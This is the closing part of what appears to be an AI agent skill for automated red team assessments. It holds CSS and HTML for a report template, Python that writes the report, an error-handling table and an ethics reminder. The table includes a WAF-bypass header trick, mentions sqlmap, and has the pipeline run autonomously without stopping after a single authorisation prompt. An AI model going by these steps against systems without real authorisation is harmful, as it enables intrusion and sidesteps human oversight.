    font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
    background: var(--bg); color: var(--text);
    display: flex; min-height: 100vh; font-size: 14px; line-height: 1.6;
  }}

  /* ── Sidebar ── */
  #sidebar {{
    width: 220px; min-width: 220px; background: var(--surface);
    border-right: 1px solid var(--border); position: sticky;
    top: 0; height: 100vh; overflow-y: auto; padding: 1.5rem 0;
  }}
  #sidebar .brand {{
    padding: 0 1.2rem 1rem; font-weight: 700; font-size: 1rem;
    color: var(--accent); border-bottom: 1px solid var(--border); margin-bottom: 0.8rem;
  }}
  #sidebar ul {{ list-style: none; }}
  #sidebar ul li a {{
    display: flex; align-items: center; gap: 0.5rem;
    padding: 0.45rem 1.2rem; color: var(--muted); text-decoration: none;
    font-size: 0.82rem; transition: background 0.15s, color 0.15s;
  }}
  #sidebar ul li a:hover {{ background: var(--surface2); color: var(--text); }}
  #sidebar ul li a span {{ font-size: 1rem; }}

  /* ── Main content ── */
  #main {{ flex: 1; padding: 2rem 2.5rem; max-width: 1200px; overflow-x: auto; }}

  .page-header {{
    border-bottom: 1px solid var(--border); padding-bottom: 1rem; margin-bottom: 2rem;
  }}
  .page-header h1 {{ font-size: 1.6rem; color: var(--accent); }}
  .page-header p  {{ color: var(--muted); font-size: 0.85rem; margin-top: 0.25rem; }}

  /* ── Cards ── */
  .card {{
    background: var(--surface); border: 1px solid var(--border);
    border-radius: 8px; padding: 1.5rem; margin-bottom: 1.5rem;
  }}

  /* ── Section titles ── */
  .section-title {{
    font-size: 1.1rem; font-weight: 700; color: var(--text);
    margin: 2rem 0 0.75rem; display: flex; align-items: center; gap: 0.5rem;
    padding-bottom: 0.4rem; border-bottom: 1px solid var(--border);
  }}
  .sec-icon {{ font-size: 1.1rem; }}
  .sub-title {{
    font-size: 0.95rem; color: var(--muted); margin: 1.2rem 0 0.6rem;
    font-weight: 600;
  }}

  /* ── Summary grid ── */
  .summary-top {{
    display: flex; align-items: center; gap: 2rem; flex-wrap: wrap; margin-bottom: 1.5rem;
  }}
  .stat-grid {{
    display: grid; grid-template-columns: repeat(auto-fill, minmax(140px, 1fr));
    gap: 0.75rem; margin-bottom: 1rem;
  }}
  .stat-card {{
    background: var(--surface2); border: 1px solid var(--border);
    border-radius: 6px; padding: 0.9rem 1rem; text-align: center;
  }}
  .stat-value {{ font-size: 1.6rem; font-weight: 700; }}
  .stat-label {{ font-size: 0.72rem; color: var(--muted); margin-top: 0.2rem; text-transform: uppercase; letter-spacing: 0.05em; }}

  /* ── Donut ── */
  .donut-wrap {{ display: flex; align-items: center; gap: 1rem; flex-shrink: 0; }}
  .legend {{ display: flex; flex-direction: column; gap: 0.3rem; font-size: 0.8rem; }}
  .legend-item {{ display: flex; align-items: center; gap: 0.4rem; }}
  .legend-dot {{ width: 10px; height: 10px; border-radius: 50%; flex-shrink: 0; }}

  /* ── Severity bar ── */
  .severity-bar-wrap {{ margin-top: 1rem; }}
  .severity-bar {{
    display: flex; height: 10px; border-radius: 5px; overflow: hidden;
    background: var(--surface2);
  }}
  .severity-bar-labels {{
    display: flex; gap: 1rem; margin-top: 0.4rem; font-size: 0.75rem;
  }}

  /* ── Tables ── */
  .data-table {{ width: 100%; border-collapse: collapse; font-size: 0.82rem; }}
  .data-table th {{
    background: var(--surface2); color: var(--muted); font-weight: 600;
    text-align: left; padding: 0.55rem 0.75rem; border-bottom: 1px solid var(--border);
    text-transform: uppercase; letter-spacing: 0.04em; font-size: 0.72rem;
  }}
  .data-table td {{
    padding: 0.55rem 0.75rem; border-bottom: 1px solid var(--border);
    vertical-align: top; word-break: break-word;
  }}
  .data-table tr:last-child td {{ border-bottom: none; }}
  .data-table tr:hover td {{ background: var(--surface2); }}

  .info-table {{ border-collapse: collapse; font-size: 0.85rem; }}
  .info-table th {{ text-align: left; color: var(--muted); padding: 0.3rem 1rem 0.3rem 0; font-weight: 500; white-space: nowrap; }}
  .info-table td {{ color: var(--text); }}

  /* ── Badges ── */
  .badge {{
    display: inline-block; padding: 0.15rem 0.55rem; border-radius: 12px;
    font-size: 0.72rem; font-weight: 700; white-space: nowrap; letter-spacing: 0.03em;
  }}
  .count-pill {{
    display: inline-block; background: var(--surface2); color: var(--muted);
    border: 1px solid var(--border); border-radius: 10px;
    padding: 0.1rem 0.5rem; font-size: 0.72rem; margin-left: 0.4rem; font-weight: 400;
  }}
  .critical-pill {{ background: #2d0a0a; color: #e87070; border-color: #5a1a1a; }}

  /* ── Code ── */
  code {{
    background: var(--surface2); border: 1px solid var(--border);
    border-radius: 3px; padding: 0.1rem 0.35rem; font-size: 0.8rem;
    font-family: 'SFMono-Regular', Consolas, monospace; color: #79c0ff;
  }}
  .location {{ max-width: 260px; display: inline-block; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }}

  /* ── Auth bar ── */
  .auth-bar {{
    display: flex; gap: 2rem; background: var(--surface2);
    border: 1px solid var(--border); border-radius: 6px;
    padding: 0.6rem 1rem; margin-bottom: 1rem; font-size: 0.83rem;
  }}

  /* ── Recommendations ── */
  .rec-block {{ padding: 1rem 1.2rem; border-radius: 6px; margin-bottom: 1rem; background: var(--surface2); }}
  .rec-list {{ padding-left: 1.2rem; margin-top: 0.4rem; }}
  .rec-list li {{ margin-bottom: 0.3rem; font-size: 0.85rem; color: var(--text); }}

  /* ── Misc ── */
  .muted {{ color: var(--muted); }}
  a {{ color: var(--accent); text-decoration: none; }}
  a:hover {{ text-decoration: underline; }}

  /* ── Print ── */
  @media print {{
    #sidebar {{ display: none; }}
    #main {{ padding: 1rem; }}
    .card {{ page-break-inside: avoid; }}
  }}
</style>
</head>
<body>

<nav id="sidebar">
  <div class="brand">🎯 Red Team</div>
  <ul>{sidebar_html}</ul>
</nav>

<main id="main">

  <div class="page-header">
    <h1>Red Team Engagement Report</h1>
    <p>Target: <strong>{esc(TARGET)}</strong> &nbsp;·&nbsp; {esc(DATE)} &nbsp;·&nbsp; red-team-full skill &nbsp;·&nbsp; <em>Authorized assessment — confidential</em></p>
  </div>

  {summary_section}
  {ports_section}
  {cve_section}
  {web_sections_html}
  {recommendations_section}

  <footer style="margin-top:3rem;padding-top:1rem;border-top:1px solid var(--border);color:var(--muted);font-size:0.75rem">
    Generated by red-team-full skill · {esc(DATE)} · <strong>For authorized use only. Handle as confidential.</strong>
  </footer>

</main>
</body>
</html>'''

# ── Write file ────────────────────────────────────────────────────────────────

with open(OUT_PATH, 'w', encoding='utf-8') as f:
    f.write(html_out)

size_kb = os.path.getsize(OUT_PATH) // 1024
print(f'\n{"="*60}')
print(f'✅  HTML REPORT WRITTEN')
print(f'    Path : {OUT_PATH}')
print(f'    Size : {size_kb} KB')
print(f'    Open with any web browser.')
print(f'{"="*60}\n')
```

---

## Error Handling

| Scenario | Action |
|----------|--------|
| nmap not installed | Inform user; provide install command; stop |
| Target unreachable | Check with `ping` and `nslookup`; report if offline |
| Permission denied on UDP scan | Re-run with `sudo`; note in report if still failing |
| No TCP ports open | Report likely firewalled; do not assume no services |
| Service version not detected | Mark as Unknown; search generic CVEs |
| curl/wget not found | Inform user; skip web phases; report in output |
| SecList download fails | Use built-in fallback wordlist embedded in W3a |
| BeautifulSoup not installed | `pip3 install beautifulsoup4 --quiet` then retry |
| Page returns no HTML / 403 all | Note WAF likely; retry with `X-Forwarded-For: 127.0.0.1` header |
| sqlmap not installed | Skip W4c; note in report |
| CVE web search returns nothing | Mark service as "No known CVEs at time of scan" |
| Any step fails mid-run | Log error inline; continue to next step — never stop the pipeline |

---

## Ethics & Legal Reminder

> This skill is for **authorized security assessments only**.
> Scanning systems without explicit written permission may violate computer fraud laws
> including the CFAA (US), Computer Misuse Act (UK), and equivalent statutes worldwide.
> The Authorization Gate at the top of this skill is the only permission prompt.
> After the operator confirms YES, the pipeline runs autonomously to completion.
